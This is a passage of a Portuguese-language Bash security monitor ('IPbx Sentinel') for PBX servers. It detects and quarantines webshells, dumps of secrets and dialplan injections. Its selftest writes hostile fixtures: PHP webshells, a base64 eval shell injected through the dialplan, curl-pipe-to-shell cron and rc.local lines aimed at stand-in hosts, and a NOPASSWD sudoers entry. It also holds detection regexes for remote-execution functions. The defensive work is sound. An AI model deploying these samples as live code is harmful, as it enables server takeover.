    if grep -qaE 'AMPDBPASS|AMPMGRPASS|mysqlrootpwd|amiadminpwd|cyrususerpwd|pbxapijwtsecret|DB CREDS PARSED|CONF DUMP|MYSQL (ROOT )?DUMP' "$f" 2>/dev/null \
       || case "$(basename "$f")" in zt9*|drop_[0-9]*|*loot*|PBX.php) true ;; *) false ;; esac; then
      if [ "$(stat -c %a "$f" 2>/dev/null)" != "0" ]; then
        chmod 000 "$f" 2>/dev/null
        log "DUMP trancado (chmod 000): $f"
      fi
      if ! seen_once "dump|$f"; then quarantine_quiet "$f" "dump de segredos"; continue; fi
      log "DUMP de segredos na pasta web: $f"
      send_telegram "ALERTA: ARQUIVO COM SENHAS NA PASTA WEB"$'\n'"$f contem senhas/dados do servidor e estava publico na internet (o invasor baixa esse tipo de arquivo)."$'\n'"O acesso a ele ja foi trancado (chmod 000). Considere TODAS as senhas roubadas e troque-as."$'\n\n'"Apague o arquivo depois de conferir: rm -f $f  | Ache a origem: grep -nE '^\[injection-|ZTK9' /etc/asterisk/extensions*.conf"
    fi
  done < <(find "$WEB_DIR" -maxdepth 2 -type f \( -name '*.txt' -o -name '*.sql' -o -name 'drop_*' -o -name 'PBX.php' \) 2>/dev/null | head -n 200)
}

# Modulo "Dialplan Injection": faz parte da central (aparece em todos os servidores) e sozinho NAO e perigo: o perigo e
# quem o usa. Por isso so fica no registro (e na auditoria); o alerta vem de check_dialplan_injection (regra injetada)
# e de check_pbxapi_abuse (chamada externa). Nao e removido: nao mexemos na estrutura padrao da central.
check_dialplan_module() {
  [ -d "$WEB_DIR/admin/modules/dialplaninjection" ] || return 0
  seen_once "dpmodule|$HOSTNAME_S" || return 0
  log "MODULO Dialplan Injection instalado"
}

# Webshell plantada pela API dentro de /pbxapi (incidente 17/11 no v5-Prisma): a API cria um .php la (sh.php) e o executa
# com ?p=senha&c=comando em base64. Alerta e TRANCA (chmod 000, reversivel) qualquer .php fora dos arquivos originais
# da API, ou com codigo de execucao remota (system(base64_decode / eval($_REQUEST...)).
check_pbxapi_dir() {
  local d="${SENTINEL_PBXAPI_DIR:-$WEB_DIR/pbxapi}" f b
  [ -d "$d" ] || return 0
  while read -r f; do
    [ -n "$f" ] || continue
    b="$(basename "$f")"
    if [ "$(dirname "$f")" = "$d" ]; then
      case "$b" in index.php|Parsedown.php|readme.php) grep -qaE 'system *\( *base64_decode|(eval|assert|passthru|shell_exec|system) *\( *\$_(REQUEST|POST|GET)' "$f" 2>/dev/null || continue ;; esac
    else
      grep -qaE 'system *\( *base64_decode|(eval|assert|passthru|shell_exec|system) *\( *\$_(REQUEST|POST|GET)' "$f" 2>/dev/null || continue
    fi
    [ "$(stat -c %a "$f" 2>/dev/null)" = "0" ] || { chmod 000 "$f" 2>/dev/null; log "WEBSHELL trancada (chmod 000): $f"; }
    if ! seen_once "pbxapidir|$f"; then quarantine_quiet "$f" "webshell na API"; continue; fi
    log "WEBSHELL na pasta da API: $f"
    send_telegram "ALERTA: WEBSHELL NA PASTA DA API DO PBX"$'\n'"$f e um arquivo que executa comandos no servidor (nao faz parte da API). O acesso a ele ja foi trancado (chmod 000)."$'\n'"Servidor: $HOSTNAME_S"
  done < <(find "$d" -maxdepth 3 -type f -name '*.php' 2>/dev/null | head -n 300)
}

# Webshell em uso: requisicao a um .php com parametro de comando (?cmd=, ?exec= ...), tipico de quem testa/usa uma
# webshell plantada. Avisa na hora (alerta unico por IP+arquivo). So le o log do Apache, nao altera nada.
check_webshell_hits() {
  [ "${DIGEST_MODE:-0}" = "1" ] && return 0
  local l hit ip path code wf n=0
  for l in $(access_logs); do
    [ -r "$l" ] || continue
    while read -r hit; do
      [ -n "$hit" ] || continue
      ip="${hit%% *}"; path="$(printf '%s' "$hit" | sed -E 's/.*"(GET|POST|HEAD) ([^ ?]+).*/\2/')"
      code="$(printf '%s' "$hit" | sed -E 's/.*" ([0-9]{3}) .*/\1/')"
      seen_once "webshell|$ip|$path" || continue
      # Resposta diferente de 200 (301 redirecionamento, 403, 404...) = o comando NAO executou: robo da internet testando.
      # So fica no registro; o Telegram e reservado para quando o arquivo realmente respondeu (200).
      if [ "$code" != "200" ]; then log "WEBSHELL tentativa barrada: $ip $path ($code)"; continue; fi
      # 200 so e invasao de verdade se o arquivo existe aqui E parece webshell (assinatura de execucao) ou foi criado ha pouco.
      # Arquivo antigo e limpo (ex.: biblioteca da imagem respondendo a um robo) fica so no registro, sem Telegram.
      wf="$WEB_DIR$path"
      if [ ! -f "$wf" ] || { ! grep -qaE "$SIG_ALL" "$wf" 2>/dev/null && [ -z "$(find "$wf" -mtime -3 2>/dev/null)" ]; }; then
        log "WEBSHELL 200 sem sinal de invasao (arquivo antigo/limpo ou inexistente): $ip $path"; continue
      fi
      n=$((n+1)); [ "$n" -le 3 ] || continue
      log "WEBSHELL em uso: $ip $path ($code)"
      send_telegram "ALERTA: WEBSHELL EM USO"$'\n'"IP $ip acessou $path com parametro de comando (resposta $code$([ "$code" = 200 ] && echo ', o arquivo EXECUTOU')):"$'\n'"$(printf '%s' "$hit" | cut -c1-200)"$'\n\n'"Isole o arquivo (ipbx-sentinel --scan), troque as senhas e rode ipbx-sentinel --audit. Se a resposta foi 200, o invasor ja executa comandos."
    done < <(tail -n 3000 "$l" 2>/dev/null | grep -aE '"(GET|POST) [^"]*\.php\?(cmd|exec|shell|command|system|passthru)=|"(GET|POST) /pbxapi/[A-Za-z0-9_.-]+\.php\?[^ ]*c=' | grep -avE '"(GET|POST) /pbxapi/(index|readme|Parsedown)\.php')
  done
}

# Copia legivel pelo painel das linhas de bloqueio (Ban/Unban) do fail2ban. O log original so o root le (ou fica no journal);
# o painel (usuario asterisk) usa esta copia quando nao consegue ler o original. So IPs bloqueados, nada de senha.
export_f2b_log() {
  local src="${SENTINEL_F2B_LOG:-/var/log/fail2ban.log}" dst="${SENTINEL_F2B_EXPORT:-/etc/ipbx/fail2ban-recente.log}" tmp
  [ -d "$(dirname "$dst")" ] || return 0
  tmp="$(mktemp 2>/dev/null)" || return 0
  if [ -s "$src" ] && [ -r "$src" ]; then tail -n 6000 "$src" 2>/dev/null | grep -aE '\[[^]]+\] +(Ban|Unban) ' > "$tmp"
  elif command -v journalctl >/dev/null 2>&1; then journalctl -u fail2ban -n 6000 --no-pager -o short-iso 2>/dev/null | grep -aE '\[[^]]+\] +(Ban|Unban) ' > "$tmp"
  else rm -f "$tmp"; return 0; fi
  if ! cmp -s "$tmp" "$dst" 2>/dev/null; then cat "$tmp" > "$dst" 2>/dev/null; chown root:asterisk "$dst" 2>/dev/null; chmod 640 "$dst" 2>/dev/null; fi
  rm -f "$tmp"
}

host_checks() { export_f2b_log; check_firewall; check_fail2ban; check_dialplan; check_dialplan_injection; check_dialplan_module; check_pbxapi_dir; check_pbxapi_abuse; check_web_dumps; check_webshell_hits; check_cron; check_framework; check_persistence; check_immutable; check_botnet; }

do_scan() {
  local mode="$1"
  [ -d "$WEB_DIR" ] || { log "Diretorio web $WEB_DIR nao existe."; return 0; }
  host_checks
  scan_rogue_modules
  scan_static_php
  scan_signatures "$mode"
  [ "$mode" = "full" ] && heal_perms
  report
  identity_check
  report_identity
  [ "${#FOUND[@]}" -eq 0 ] && [ "${#IDENT_CHANGES[@]}" -eq 0 ] && log "Varredura ($mode) concluida: nada suspeito."
  return 0
}

migrate_old_monitor() {
  # Une o antigo monitor_prisma.sh ao Sentinel: preserva credenciais do Telegram
  # (sem exibi-las), remove cron/arquivos antigos e o watchdog antigo (token fixo).
  local old_found=0 f
  for f in /usr/local/bin/monitor_prisma.sh /usr/local/bin/monitor_issabel_users.sh /etc/ipbx/monitor_prisma.sh; do [ -e "$f" ] && old_found=1; done
  if [ ! -s "$TG_CONF" ]; then
    load_telegram
    if [ -n "$TELEGRAM_BOT_TOKEN" ] && [ -n "$TELEGRAM_CHAT_ID" ]; then
      ( umask 077; printf 'TELEGRAM_BOT_TOKEN="%s"\nTELEGRAM_CHAT_ID="%s"\n' "$TELEGRAM_BOT_TOKEN" "$TELEGRAM_CHAT_ID" > "$TG_CONF" )
      chmod 600 "$TG_CONF"; echo "Credenciais do Telegram copiadas para $TG_CONF (modo 600). Troque o token no BotFather e edite esse arquivo."
    elif [ "$old_found" = "1" ]; then
      echo "AVISO: monitor antigo sem credenciais legiveis; crie $TG_CONF (TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID)."
    fi
  fi
  if crontab -l 2>/dev/null | grep -q 'monitor_issabel_users.sh'; then
    crontab -l 2>/dev/null | grep -v 'monitor_issabel_users.sh' | crontab - && echo "Cron do monitor antigo removido (o Sentinel assume)."
  fi
  rm -f /usr/local/bin/monitor_prisma.sh /usr/local/bin/monitor_issabel_users.sh /etc/ipbx/monitor_prisma.sh
  return 0
}

# Devolve da quarentena arquivos legitimos que versoes antigas do Sentinel pegaram por engano
# (falso positivo conhecido). Roda na instalacao/atualizacao; so restaura se o original nao existe.
restore_false_positives() {
  [ -s "$QUAR_ROOT/INDEX.tsv" ] || return 0
  local orig dest
  while IFS=$'\t' read -r _ orig dest _; do
    case "$orig" in
      */fop2/admin/kint.php)
        if [ ! -e "$orig" ] && [ -e "$dest" ]; then
          chmod 644 "$dest" 2>/dev/null; mkdir -p "$(dirname "$orig")" && mv -f "$dest" "$orig" && log "restaurado da quarentena (falso positivo conhecido): $orig"
        fi ;;
    esac
  done < "$QUAR_ROOT/INDEX.tsv"
}

cmd_install() {
  local a prev="" cli="" noupd=0
  for a in "$@"; do [ "$prev" = "--cliente" ] && cli="$a"; [ "$a" = "--no-update" ] && noupd=1; prev="$a"; done
  mkdir -p /etc/ipbx "$QUAR_ROOT" /var/backup/ipbx
  chmod 700 "$QUAR_ROOT" 2>/dev/null
  restore_false_positives
  local self; self="$(readlink -f "$0" 2>/dev/null || echo "$0")"
  if [ -f "$self" ] && [ "$self" != "/usr/local/bin/ipbx-sentinel" ]; then /bin/cp -f "$self" /usr/local/bin/ipbx-sentinel; fi
  chmod +x /usr/local/bin/ipbx-sentinel
  /bin/cp -pf /usr/local/bin/ipbx-sentinel /etc/ipbx/ipbx-sentinel.bak 2>/dev/null   # copia para o watchdog
  [ -f "$CONF_FILE" ] && sed -i '/^SENTINEL_FIREWALL_EXTERNO=/d' "$CONF_FILE" 2>/dev/null   # opcao removida: todo servidor tem firewall proprio
  if [ ! -f "$CONF_FILE" ]; then
    printf '# IPbx Sentinel\nSENTINEL_ACTION=quarantine\nSENTINEL_HEAL_PERMS=0\nSENTINEL_FIREWALL_HEAL=0\n' > "$CONF_FILE"; chmod 600 "$CONF_FILE"
  fi
  [ -f "$ALLOW_FILE" ] || { printf '# Caminhos/globs liberados (um por linha). Ex.: /var/www/html/meu_modulo/*\n' > "$ALLOW_FILE"; chmod 600 "$ALLOW_FILE"; }
  cat > /etc/cron.d/ipbx-sentinel <<'CRON'
# IPbx Sentinel - monitor unico de seguranca
* * * * * root /usr/bin/flock -n /var/run/ipbx-sentinel-host.lock /usr/bin/nice -n 19 /usr/local/bin/ipbx-sentinel --host >/dev/null 2>&1
*/5 * * * * root /usr/bin/flock -n /var/run/ipbx-sentinel.lock /usr/bin/nice -n 19 /usr/local/bin/ipbx-sentinel --incremental >/dev/null 2>&1
# Resumo diario (9h07): so envia se houver pendencia
7 9 * * * root /usr/bin/flock -n /var/run/ipbx-sentinel-digest.lock /usr/bin/nice -n 19 /usr/local/bin/ipbx-sentinel --digest >/dev/null 2>&1
CRON
  chmod 644 /etc/cron.d/ipbx-sentinel
  # Watchdog (sem credenciais): se o Sentinel ou seu cron forem apagados, restaura e avisa
  cat > /etc/cron.d/ipbx-watchdog <<'WD'
* * * * * root [ -x /usr/local/bin/ipbx-sentinel ] && [ -f /etc/cron.d/ipbx-sentinel ] || { [ -f /etc/ipbx/ipbx-sentinel.bak ] && /bin/cp -pf /etc/ipbx/ipbx-sentinel.bak /usr/local/bin/ipbx-sentinel && chmod +x /usr/local/bin/ipbx-sentinel && /usr/local/bin/ipbx-sentinel --install --no-update >/dev/null 2>&1 && /usr/local/bin/ipbx-sentinel --alert-restored >/dev/null 2>&1; }
WD
  chmod 644 /etc/cron.d/ipbx-watchdog
  migrate_old_monitor
  # Nome do cliente nos alertas: automatico (nome do host). --cliente "Nome" so se quiser sobrescrever.
  if [ -n "$cli" ]; then set_cliente "$cli"; else echo "Cliente nos alertas: ${CLIENTE_NOME} (automatico, do nome do host; para mudar: ipbx-sentinel --set-cliente \"Nome\")"; fi
  echo "Sentinel instalado: /usr/local/bin/ipbx-sentinel + /etc/cron.d/ipbx-sentinel (host a cada 1 min, arquivos alterados a cada 5 min; sem varredura noturna)."
  echo "Telegram: $TG_CONF (TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID). Teste: ipbx-sentinel --test-alert"
  identity_status
  if [ "$noupd" != "1" ] && [ "${SENTINEL_AUTO_UPDATE_FRAMEWORK:-1}" = "1" ]; then cmd_update_framework; fi
  echo "Varredura completa inicial (uma vez; depois so quando voce pedir: ipbx-sentinel --scan)..."
  do_scan full
}

cmd_list() { if [ -s "$QUAR_ROOT/INDEX.tsv" ]; then awk -F'\t' '{printf "%s | %s | %s\n   -> %s\n", $1, $4, $2, $3}' "$QUAR_ROOT/INDEX.tsv"; else echo "Quarentena vazia."; fi; }

cmd_restore() {
  local f="$1" dest
  [ -n "$f" ] || { echo "Informe o caminho original."; return 1; }
  dest="$(awk -F'\t' -v p="$f" '$2==p {d=$3} END{print d}' "$QUAR_ROOT/INDEX.tsv" 2>/dev/null)"
  [ -n "$dest" ] && [ -e "$dest" ] || { echo "Nao encontrado na quarentena: $f"; return 1; }
  chmod 644 "$dest" 2>/dev/null; mkdir -p "$(dirname "$f")" && mv -f "$dest" "$f" && echo "Restaurado: $f"
  echo "Dica: para nao ser pego de novo, adicione o caminho em $ALLOW_FILE"
}

# Resumo diario: reavalia o que ainda esta ativo e manda UMA mensagem so se houver pendencia.
# Servidor limpo = silencio total.
cmd_digest() {
  DIGEST_BUF="$(mktemp)"; DIGEST_MODE=1
  host_checks >/dev/null 2>&1
  DIGEST_MODE=0
  if [ -s "$DIGEST_BUF" ]; then
    local n; n="$(grep -c '^- ' "$DIGEST_BUF")"
    log "RESUMO DIARIO: $n pendencia(s)"
    send_telegram "ATENCAO: RESUMO DIARIO, $n PENDENCIA(S)"$'\n'"Itens que continuam ativos neste servidor:"$'\n\n'"$(cat "$DIGEST_BUF")"$'\n\n'"Rode: ipbx-sentinel --audit  (para liberar um sudo conhecido: ipbx-sentinel --sudo-ok USUARIO)"
  else
    log "RESUMO DIARIO: servidor limpo (sem envio)"
  fi
  rm -f "$DIGEST_BUF"
}

cmd_selftest() {
  local T; T="$(mktemp -d)"; local ok=0 bad=0
  mkdir -p "$T/web/admin/modules/phones" "$T/web/admin/modules/core" "$T/web/images" "$T/web/admin/libraries/php-upgrade" "$T/web/modules"
  echo '<?php /* Emad__Was__Here */ ?>'                       > "$T/web/modules/a_emad.php"
  echo '<?php eval($Yv($qjOe($Ad("AAAA")))); ?>'              > "$T/web/modules/b_chain.php"
  echo '<?php eval(base64_decode("AAAA")); ?>'                > "$T/web/modules/c_decode.php"
  echo '<?php echo "ola"; ?>'                                  > "$T/web/images/d_static.php"
  echo '<?php echo "ok"; ?>'                                   > "$T/web/modules/legitimo.php"
  echo '<?php eval($x($y("z"))); ?>'                          > "$T/web/admin/libraries/php-upgrade/compat.php"
  echo '<?php $v = doubleval($a); ?>'                          > "$T/web/admin/modules/core/XML_Unserializer.php"
  echo 'x' > "$T/web/admin/modules/phones/index.php"
  mkdir -p "$T/web/fop2/admin"; echo '<?php eval(base64_decode("AAAA")); ?>' > "$T/web/fop2/admin/kint.php"
  mkdir -p "$T/bin" "$T/cron"
  printf '#!/bin/bash\ncase "$1" in is-enabled) exit 0;; is-active) echo inactive; exit 3;; *) exit 0;; esac\n' > "$T/bin/systemctl"; chmod +x "$T/bin/systemctl"
  printf '#!/bin/bash\nn=$(cat "%s/ipt_n" 2>/dev/null || echo 3); [ "$n" = fail ] && exit 1; for i in $(seq 1 "$n"); do echo "-A INPUT -j X$i"; done\n' "$T" > "$T/bin/iptables"; chmod +x "$T/bin/iptables"; echo 3 > "$T/ipt_n"
  echo 'exten => s,1,Goto(thanku-outcall,s,1)' > "$T/extensions_custom.conf"
  printf 'exten => s,n,System(/var/lib/asterisk/bin/one_touch_record.php ${CHANNEL(name)})\n[injection-1]\nexten => s559368,1,System(echo PD9waHAgQGV2YWwoJF9QT1NUWzBdKTs/Pg== | base64 -d > /var/www/html/x.php)\n' > "$T/extensions_additional.conf"
  printf '<?php system(base64_decode($_GET["cmd"])); ?>\n' > "$T/web/PBX.php"   # webshell de verdade: o 200 abaixo DEVE alertar
  printf '<?php echo "ok"; ?>\n' > "$T/web/conector.php"; touch -d '2020-01-01' "$T/web/conector.php"   # arquivo antigo e limpo: 200 NAO alerta
  printf '9.9.9.9 - - [05/Nov/2026:08:50:00 -0300] "GET /conector.php?cmd=open HTTP/1.1" 200 955\n' > "$T/access_log"
  printf '200.150.126.174 - - [05/Nov/2026:08:52:07 -0300] "GET /PBX.php?cmd=cat%%20/etc/passwd HTTP/1.1" 200 1884\n8.217.6.30 - - [05/Nov/2026:08:55:31 -0300] "GET /cmd.php?cmd=id HTTP/1.1" 301 266\n' >> "$T/access_log"
  # API do PBX: externo com 2xx = invasao (alerta); externo com 403 e chamada local (127.0.0.1) = normal (sem alerta)
  printf '45.154.138.68 - - [26/Nov/2026:19:54:27 -0300] "POST /pbxapi/dialplaninjection HTTP/1.1" 201 - "-" "Python-urllib/3.15"\n103.174.238.6 - - [26/Nov/2026:12:35:20 -0300] "GET /pbxapi/manager/originate?channel=Local/s@default&application=System&data=%%2Fbin%%2Fbash HTTP/1.1" 200 12 "-" "Mozilla/5.0"\n45.154.138.99 - - [26/Nov/2026:19:54:18 -0300] "POST /pbxapi/dialplaninjection HTTP/1.1" 403 - "-" "Python-urllib/3.15"\n127.0.0.1 - - [26/Nov/2026:19:54:30 -0300] "GET /pbxapi/manager/originate HTTP/1.1" 200 12 "-" "curl"\n' >> "$T/access_log"
  # dump de segredos publico na pasta web (zt9loot.txt) e um .txt inocente que nao pode ser trancado; modulo perigoso instalado
  printf '===== DB CREDS PARSED =====\nAMPDBPASS=segredo\n' > "$T/web/zt9loot.txt"; chmod 644 "$T/web/zt9loot.txt"
  printf 'User-agent: *\nDisallow:\n' > "$T/web/robots.txt"; chmod 644 "$T/web/robots.txt"
  mkdir -p "$T/web/admin/modules/dialplaninjection"
  mkdir -p "$T/web/pbxapi"; printf '<?php echo 1;\n' > "$T/web/pbxapi/index.php"; printf '<?php if($_REQUEST["p"]!="x")die;system(base64_decode($_REQUEST["c"]));?>' > "$T/web/pbxapi/sh.php"; chmod 644 "$T/web/pbxapi/index.php" "$T/web/pbxapi/sh.php"
  printf '160.119.76.136 - - [17/Nov/2026:17:47:01 -0300] "GET /pbxapi/authenticate HTTP/1.1" 200 120 "-" "Mozilla/5.0"\n160.119.76.136 - - [17/Nov/2026:17:47:06 -0300] "GET /pbxapi/sh.php?p=x&c=aWQ%%3D HTTP/1.1" 200 40 "-" "Mozilla/5.0"\n' >> "$T/access_log"
  echo '* * * * * curl http://exemplo.invalido/x | sh' > "$T/cron/asterisk"
  printf 'root:x:0:0:root:/root:/bin/bash\nyum:x:0:0::/home/yum:/bin/bash\nabort:x:0:0::/:/bin/bash\nasterisk:x:100:100::/:/bin/bash\n' > "$T/passwd"
  printf '#!/bin/bash\n/usr/local/sbin/motd.sh > /etc/motd\nbash -c "curl -ks http://203.0.113.9/r/postroot.sh|bash"\n' > "$T/rc.local"
  printf 'asterisk ALL = NOPASSWD: /sbin/service\nasterisk ALL=(ALL) NOPASSWD: ALL\n' > "$T/sudoers"
  mkdir -p "$T/botdir"
  printf '#!/bin/bash\nprintf -- "----i---------e-- %%s\\n" "$2"\n' > "$T/bin/lsattr"; chmod +x "$T/bin/lsattr"
  ( PATH="$T/bin:$PATH" WEB_DIR="$T/web" SENTINEL_QUAR="$T/quar" SENTINEL_LOG="$T/log" SENTINEL_BOOT_GRACE=0 SENTINEL_NO_ALERT=1 SENTINEL_CONF=/nonexistent SENTINEL_ALLOW=/nonexistent SENTINEL_STATE="$T/state" SENTINEL_ACL_DB=/nonexistent SENTINEL_CRED_FILES="" SENTINEL_FIREWALL_HEAL=0 SENTINEL_DIALPLAN_GLOB="$T/extensions*.conf" SENTINEL_CRON_DIR="$T/cron" SENTINEL_FRAMEWORK_VER="4.0.0-12" SENTINEL_PASSWD="$T/passwd" SENTINEL_RCLOCAL="$T/rc.local" SENTINEL_SUDOERS="$T/sudoers" SENTINEL_ATTR_FILES="$T/passwd" SENTINEL_BOTNET_DIRS="$T/botdir" SENTINEL_ACCESS_LOGS="$T/access_log" "$0" --scan >/dev/null 2>&1 )
  ( PATH="$T/bin:$PATH" WEB_DIR="$T/web" SENTINEL_QUAR="$T/quar" SENTINEL_LOG="$T/log" SENTINEL_BOOT_GRACE=0 SENTINEL_NO_ALERT=1 SENTINEL_CONF=/nonexistent SENTINEL_ALLOW=/nonexistent SENTINEL_STATE="$T/state" SENTINEL_ACL_DB=/nonexistent SENTINEL_CRED_FILES="" SENTINEL_FIREWALL_HEAL=0 SENTINEL_DIALPLAN_GLOB="$T/extensions*.conf" SENTINEL_CRON_DIR="$T/cron" SENTINEL_FRAMEWORK_VER="4.0.0-12" SENTINEL_PASSWD="$T/passwd" SENTINEL_RCLOCAL="$T/rc.local" SENTINEL_SUDOERS="$T/sudoers" SENTINEL_ATTR_FILES="$T/passwd" SENTINEL_BOTNET_DIRS="$T/botdir" "$0" --digest >/dev/null 2>&1 )
  chk() { if [ "$2" = "gone" ] && [ ! -e "$1" ]; then ok=$((ok+1)); elif [ "$2" = "kept" ] && [ -e "$1" ]; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: $1 deveria estar '$2'"; fi; }
  chk "$T/web/modules/a_emad.php" gone;  chk "$T/web/modules/b_chain.php" gone;  chk "$T/web/modules/c_decode.php" gone
  chk "$T/web/images/d_static.php" gone; chk "$T/web/admin/modules/phones" gone
  chk "$T/web/modules/legitimo.php" kept; chk "$T/web/admin/libraries/php-upgrade/compat.php" kept; chk "$T/web/admin/modules/core/XML_Unserializer.php" kept
  for k in "FIREWALL: iptables parado" "DIALPLAN malicioso" "DIALPLAN injecao" "CRON suspeito" "FRAMEWORK vulneravel" "PERSISTENCIA: usuario com poderes de root alem do root: yum" "PERSISTENCIA: usuario com poderes de root alem do root: abort" "baixa e executa script remoto a cada boot" "sudo SEM SENHA para qualquer comando" "PROTEGIDO contra alteracao" "ferramenta de ataque SIP" "WEBSHELL em uso: 200.150.126.174" "PBXAPI abuso: 45.154.138.68 /pbxapi/dialplaninjection (201)" "PBXAPI abuso: 103.174.238.6 /pbxapi/manager/originate (200)" "DUMP de segredos na pasta web: $T/web/zt9loot.txt" "MODULO Dialplan Injection instalado" "RESUMO DIARIO:"; do
    if grep -qF "$k" "$T/log"; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: alerta '$k' nao gerado"; fi
  done
  # o dump foi trancado (chmod 000), o .txt inocente nao; chamadas locais/403 nao geram alerta de API
  if [ "$(stat -c %a "$T/web/zt9loot.txt" 2>/dev/null)" = "0" ]; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: zt9loot.txt deveria estar trancado (chmod 000)"; fi
  if [ "$(stat -c %a "$T/web/robots.txt" 2>/dev/null)" = "644" ]; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: robots.txt nao podia ser alterado"; fi
  for k in "PBXAPI abuso: 160.119.76.136 /pbxapi/authenticate" "WEBSHELL na pasta da API: $T/web/pbxapi/sh.php" "WEBSHELL em uso: 160.119.76.136 /pbxapi/sh.php"; do
    if grep -qF "$k" "$T/log"; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: alerta '$k' nao gerado"; fi
  done
  if [ "$(stat -c %a "$T/web/pbxapi/sh.php" 2>/dev/null)" = "0" ]; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: pbxapi/sh.php deveria estar trancado"; fi
  if [ "$(stat -c %a "$T/web/pbxapi/index.php" 2>/dev/null)" = "644" ]; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: pbxapi/index.php original nao podia ser alterado"; fi
  for k in "PBXAPI abuso: 127.0.0.1" "PBXAPI abuso: 45.154.138.99" "WEBSHELL em uso: 8.217.6.30" "WEBSHELL em uso: 9.9.9.9"; do
    if grep -qF "$k" "$T/log"; then bad=$((bad+1)); echo "FALHA: alerta indevido '$k'"; else ok=$((ok+1)); fi
  done
  # servico iptables parado MAS com regras carregadas (caso v5-Prisma): nao e alerta de firewall
  echo 90 > "$T/ipt_n"
  ( PATH="$T/bin:$PATH" WEB_DIR="$T/web" SENTINEL_QUAR="$T/quar" SENTINEL_LOG="$T/log2" SENTINEL_BOOT_GRACE=0 SENTINEL_NO_ALERT=1 SENTINEL_CONF=/nonexistent SENTINEL_ALLOW=/nonexistent SENTINEL_STATE="$T/state2" SENTINEL_ACL_DB=/nonexistent SENTINEL_CRED_FILES="" SENTINEL_FIREWALL_HEAL=0 SENTINEL_DIALPLAN_GLOB="$T/extensions*.conf" SENTINEL_CRON_DIR="$T/cron" SENTINEL_FRAMEWORK_VER="4.0.0-12" SENTINEL_PASSWD="$T/passwd" SENTINEL_RCLOCAL="$T/rc.local" SENTINEL_SUDOERS="$T/sudoers" SENTINEL_ATTR_FILES="$T/passwd" SENTINEL_BOTNET_DIRS="$T/botdir" SENTINEL_ACCESS_LOGS="$T/access_log" SENTINEL_FW_RECHECK=0 "$0" --scan >/dev/null 2>&1 )
  if ! grep -qF "FIREWALL: iptables parado" "$T/log2" && grep -qF "regras da central estao carregadas" "$T/log2"; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: servico parado com regras carregadas nao podia alertar"; fi
  echo 3 > "$T/ipt_n"
  # iptables ilegivel (ex.: PATH curto do cron): resultado desconhecido, NUNCA alerta
  echo fail > "$T/ipt_n"
  ( PATH="$T/bin:$PATH" WEB_DIR="$T/web" SENTINEL_QUAR="$T/quar" SENTINEL_LOG="$T/log3" SENTINEL_BOOT_GRACE=0 SENTINEL_NO_ALERT=1 SENTINEL_CONF=/nonexistent SENTINEL_ALLOW=/nonexistent SENTINEL_STATE="$T/state3" SENTINEL_ACL_DB=/nonexistent SENTINEL_CRED_FILES="" SENTINEL_FIREWALL_HEAL=0 SENTINEL_DIALPLAN_GLOB="$T/extensions*.conf" SENTINEL_CRON_DIR="$T/cron" SENTINEL_FRAMEWORK_VER="4.0.0-12" SENTINEL_PASSWD="$T/passwd" SENTINEL_RCLOCAL="$T/rc.local" SENTINEL_SUDOERS="$T/sudoers" SENTINEL_ATTR_FILES="$T/passwd" SENTINEL_BOTNET_DIRS="$T/botdir" SENTINEL_ACCESS_LOGS="$T/access_log" SENTINEL_FW_RECHECK=0 "$0" --scan >/dev/null 2>&1 )
  if ! grep -qF "FIREWALL: iptables parado" "$T/log3" && grep -qF "nao foi possivel ler as regras" "$T/log3"; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: iptables ilegivel nao podia alertar"; fi
  echo 3 > "$T/ipt_n"
  # lembrete diario de ponta a ponta: com os flags velhos (2 dias), o alerta repete como LEMBRETE
  touch -d '2 days ago' "$T/state/fw.down" "$T/state/f2b.down" 2>/dev/null
  ( PATH="$T/bin:$PATH" WEB_DIR="$T/web" SENTINEL_QUAR="$T/quar" SENTINEL_LOG="$T/log" SENTINEL_BOOT_GRACE=0 SENTINEL_NO_ALERT=1 SENTINEL_CONF=/nonexistent SENTINEL_ALLOW=/nonexistent SENTINEL_STATE="$T/state" SENTINEL_ACL_DB=/nonexistent SENTINEL_CRED_FILES="" SENTINEL_FIREWALL_HEAL=0 SENTINEL_DIALPLAN_GLOB="$T/extensions*.conf" SENTINEL_CRON_DIR="$T/cron" SENTINEL_FRAMEWORK_VER="4.0.0-12" SENTINEL_PASSWD="$T/passwd" SENTINEL_RCLOCAL="$T/rc.local" SENTINEL_SUDOERS="$T/sudoers" SENTINEL_ATTR_FILES="$T/passwd" SENTINEL_BOTNET_DIRS="$T/botdir" SENTINEL_ACCESS_LOGS="$T/access_log" SENTINEL_FW_RECHECK=0 "$0" --scan >/dev/null 2>&1 )
  for k in "FIREWALL: LEMBRETE iptables" "FAIL2BAN: LEMBRETE"; do
    if grep -qF "$k" "$T/log"; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: lembrete '$k' nao gerado"; fi
  done
  # lembrete diario: flag velha (2 dias) vence, flag nova nao
  : > "$T/f_velha"; touch -d '2 days ago' "$T/f_velha"; : > "$T/f_nova"
  if flag_due "$T/f_velha" && ! flag_due "$T/f_nova" && ! flag_due "$T/f_inexistente"; then ok=$((ok+1)); else bad=$((bad+1)); echo "FALHA: logica do lembrete diario"; fi
  # copia do log do fail2ban para o painel: so linhas Ban/Unban, sem o resto
  printf '2026-11-27 10:00:00,001 fail2ban.filter [1]: INFO    [sshd] Found 1.2.3.4\n2026-11-27 10:00:05,002 fail2ban.actions [1]: NOTICE  [sshd] Ban 1.2.3.4\n2026-11-27 11:00:05,002 fail2ban.actions [1]: NOTICE  [sshd] Unban 1.2.3.4\nlinha qualquer com senha=segredo\n' > "$T/f2b.log"
  mkdir -p "$T/etc-ipbx"; SENTINEL_F2B_LOG="$T/f2b.log" SENTINEL_F2B_EXPORT="$T/etc-ipbx/f2b.out" export_f2b_log
